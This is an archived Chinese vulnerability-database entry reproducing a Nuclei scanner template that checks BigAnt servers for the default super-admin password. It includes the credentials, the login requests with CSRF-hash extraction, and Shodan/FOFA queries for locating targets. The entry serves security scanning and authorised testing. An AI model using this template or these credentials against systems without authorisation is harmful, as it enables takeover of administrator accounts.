---
title: 'bigant-default-login: BigAnt - Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: BigAnt
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/bigant/bigant-default-login.yaml
biupoc_url: https://poc.biu.life/ti/wvtojXp0YaRs12gAtd3oUk0wC30J1VWFUeZLOuqT46ikQ8uQ9FUDS1PBtbSrOAk_CQFPr74MUjPk-BI0lTi4MucqLw
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.4
- https://www.bigantsoft.com/support/faq/1-22_I_forgot_my_Admin_password_to_BigAnt_server_how_can_I_reset_it.html
- https://www.bigantsoft.com/download/User%20Guide%20for%20BigAnt%20Server%205.2.pdf
- https://www.bigantsoft.com/support/faq/2-4_How_to_switch_login_accounts_System_admin_Security_admin_Audit_admin_super_admin.html
- https://www.bigantsoft.com/download/User%20Guide%20for%20BigAnt%20Server%205.5.pdf
---

# bigant-default-login: BigAnt - Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wvtojXp0YaRs12gAtd3oUk0wC30J1VWFUeZLOuqT46ikQ8uQ9FUDS1PBtbSrOAk_CQFPr74MUjPk-BI0lTi4MucqLw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：BigAnt
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Misconfiguratoin leads to Default Login into BigAnt Super Admin Account.

## PoC

```yaml
id: bigant-default-login

info:
  name: BigAnt - Default Password
  author: ritikchaddha
  severity: critical
  description: |
    Misconfiguratoin leads to Default Login into BigAnt Super Admin Account.
  reference:
    - https://www.bigantsoft.com/support/faq/2-4_How_to_switch_login_accounts_System_admin_Security_admin_Audit_admin_super_admin.html#:~:text=How%2Dto-,How%20to%20switch%20login%20accounts%3A%20System%20admin%2FSecurity%20admin%2F,password%20is%20123456%20by%20default.
  classification:
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"BigAnt"
    fofa-query: title="BigAnt"
  tags: default-login,bigant,vuln

variables:
  username: "superadmin"
  password: "123456"

http:
  - raw:
      - |
        GET /index.php/Home/login/index.html HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /index.php/Home/Login/login_post.html HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        saas=default&account={{username}}&password={{base64(password)}}&to=admin&app=&__hash__={{hash}}&__hash__={{hash}}&submit=

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "Login Successfully! Loading..."
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        name: hash
        group: 1
        regex:
          - 'name="__hash__" content="([0-9a-z_]+)"'
        internal: true
# digest: 4a0a004730450221008f40707a1299194ff05324b0141d0db91aa2ff4d804c443e028e1a8e6c3fd97f022022fbbc63c2dd8d23a85d5dc81fa35ba5202e31607257113635a2b2d30a67b706:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bigant-default-login-bigant-default-password.yaml`](../../pocs/2025/2025_bigant-default-login-bigant-default-password.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/bigant/bigant-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.4
- https://www.bigantsoft.com/support/faq/1-22_I_forgot_my_Admin_password_to_BigAnt_server_how_can_I_reset_it.html
- https://www.bigantsoft.com/download/User%20Guide%20for%20BigAnt%20Server%205.2.pdf
- https://www.bigantsoft.com/support/faq/2-4_How_to_switch_login_accounts_System_admin_Security_admin_Audit_admin_super_admin.html
- https://www.bigantsoft.com/download/User%20Guide%20for%20BigAnt%20Server%205.5.pdf
